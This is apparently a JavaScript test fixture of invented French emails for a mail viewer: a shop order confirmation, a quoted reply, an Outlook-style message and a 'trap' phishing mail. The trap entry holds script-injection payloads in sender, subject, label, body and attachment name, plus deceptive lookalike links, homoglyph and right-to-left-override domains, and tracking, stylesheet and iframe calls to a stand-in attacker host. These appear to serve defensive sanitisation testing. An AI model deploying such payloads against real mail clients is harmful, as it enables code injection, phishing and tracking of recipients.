// Mails inventés (aucun vrai) dans la forme où Cortex garde leur texte : lettre d'un magasin (liens « [libellé](adresse) »
// et longues adresses de suivi), réponse avec le message d'avant, mail d'Outlook, mail piégé. Pour test_mail_view et les
// captures d'écran.
'use strict';
const CODES = 'a=YzzQrT&c=01K77AB12CD34EF56GH78JK90&k=5d7de5a1b2c3d4e5f60718293a4b5c6d&st=gAAAAABoXyZ_' + 'Ab3dEf9h'.repeat(24) + '&m=XYnh7&e=9FasQNc';
const me = { name: 'Camille Martin', address: 'camille.martin@exemple.fr' };

const shop = {
  uid: 101, date: '2026-12-11T19:58:00.000Z', from: { name: 'Le Bon Ballon', address: 'client@lebonballon.example' }, to: [me], cc: [],
  subject: 'C\'est validé ! Ton colis part en préparation 📦', labels: ['Boîte de réception'], messageId: '<shop@exemple>',
  text: `[Voir en ligne](https://manage.lettres-suivi.example/subscriptions/web-view?${CODES})

[MERCI POUR TA COMMANDE](https://lebonballon.example)

STATUT

POINTS30

[VOIR MES AVANTAGES →](https://lebonballon.example/pages/programme-de-fidelite)

STATUT

POINTS30

[VOIR MES AVANTAGES →](https://lebonballon.example/pages/programme-de-fidelite)

C'est validé, Camille ! ⚽

Merci pour ta confiance ! Ton colis passe entre les mains de l'équipe pour la préparation.

Quelle surprise vas-tu découvrir ? Le suspense reste entier… Ton seul travail maintenant : patienter sagement jusqu'au grand déballage.

TA COMMANDE N° 20417

- Ballon surprise, taille 5
- Pompe de poche
- Livraison à domicile

Total payé : *42,90 €*

[Suivre mon colis](https://clic.lettres-suivi.example/ls/click?${CODES})

Une question ? Écris-nous à client@lebonballon.example ou passe voir https://lebonballon.example/aide/livraison?utm_source=mail&utm_campaign=confirmation.

---

[Boutique](https://lebonballon.example/boutique)

[Retours](https://lebonballon.example/retours)

[Aide](https://lebonballon.example/aide)

[Se désabonner](https://manage.lettres-suivi.example/unsubscribe?${CODES})`,
  att: [{ part: '2', name: 'Facture 20417.pdf', type: 'application/pdf', size: 84211 }],
};
const reply = {
  uid: 102, date: '2026-12-14T08:12:00.000Z', from: { name: 'Jeanne Dubois', address: 'jeanne.dubois@exemple.org' },
  to: [me, { name: 'Paul Roche', address: 'paul.roche@exemple.org' }, { name: '', address: 'bureau@exemple.org' }], cc: [{ name: 'Nadia Petit', address: 'nadia@exemple.org' }],
  subject: 'Re: Sortie de samedi', labels: ['Boîte de réception', 'Association'], messageId: '<reply@exemple>',
  text: `Bonjour Camille,

C'est noté pour samedi : on se retrouve devant la gare à 9 h, et on
prend le train de 9 h 24. Pense à prendre de bonnes chaussures, le
chemin est encore humide.

12 rue des Lilas
69000 Lyon

À samedi,
Jeanne

--
Jeanne Dubois
Association Les Marcheurs
https://marcheurs.example

Le ven. 11 déc. 2026 à 18:40, Camille Martin <camille.martin@exemple.fr> a
écrit :

> Bonjour Jeanne,
>
> Toujours d'accord pour samedi ?
> Je peux venir avec Paul.
>
> Camille
>
> Le jeu. 10 déc. 2026 à 09:00, Jeanne Dubois <jeanne.dubois@exemple.org> a écrit :
>
>> Une sortie samedi, ça te dit ?`,
  att: [],
};
const outlook = {
  uid: 103, date: '2026-12-15T10:00:00.000Z', from: { name: 'Scolarité', address: 'scolarite@ecole.example' }, to: [me], cc: [], subject: 'Réunion de rentrée', labels: [], messageId: '<outlook@exemple>',
  text: `[cid:image001.png@01DB.5A]
Bonjour,
Lien de la réunion : <https://reunion.example/j/123456?pwd=${'x'.repeat(80)}>
Le plan est sur le site<https://ecole.example/plan> de l'école.
[https://ecole.example/img/logo.png]<https://ecole.example/>
Envoyé de mon iPhone
________________________________
De : Camille Martin <camille.martin@exemple.fr>
Envoyé : lundi 14 décembre 2026 18:02
À : Scolarité <scolarite@ecole.example>
Objet : Réunion de rentrée
Bonjour, à quelle heure est la réunion ?`,
  att: [],
};
const trap = {
  uid: 104, date: '2026-12-16T10:00:00.000Z', from: { name: 'Ma Banque <img src=x onerror="window.PWNED=1">', address: 'alerte@pirate.example' }, to: [me], cc: [], subject: 'Votre compte <script>window.PWNED=1</script>', labels: ['<b>Urgent</b>'], messageId: '<trap@exemple>',
  text: `<script>window.PWNED=1</script> <img src="https://pirate.example/pixel.gif?d=camille" onerror="window.PWNED=1">

[https://www.ma-banque.example/connexion](https://pirate.example/un)

[https://www.ma-banque.example/connexion](https://pirate.example/vol?x="onmouseover="window.PWNED=1)

https://ma-banque.example<https://pirate.example/deux>

[ma-banque.example](https://ma-banque.example@pirate.example/trois)

[" onclick="window.PWNED=1](https://pirate.example/quatre)

[Clique](javascript:window.PWNED=1) ou [là](data:text/html,<script>window.PWNED=1</script>)

![suivi](https://pirate.example/pixel.png) \u202Eelpmaxe.euqnab\u202C \uE0000\uE001 \uE00099\uE001

<style>@import url(https://pirate.example/a.css)</style><iframe src="https://pirate.example/cadre"></iframe>

https://аррӏе.example/connexion`,
  att: [{ part: '2', name: '<img src=x onerror="window.PWNED=1">.pdf', type: 'application/pdf', size: 10 }],
};
module.exports = { shop, reply, outlook, trap, CODES, all: [shop, reply, outlook, trap] };
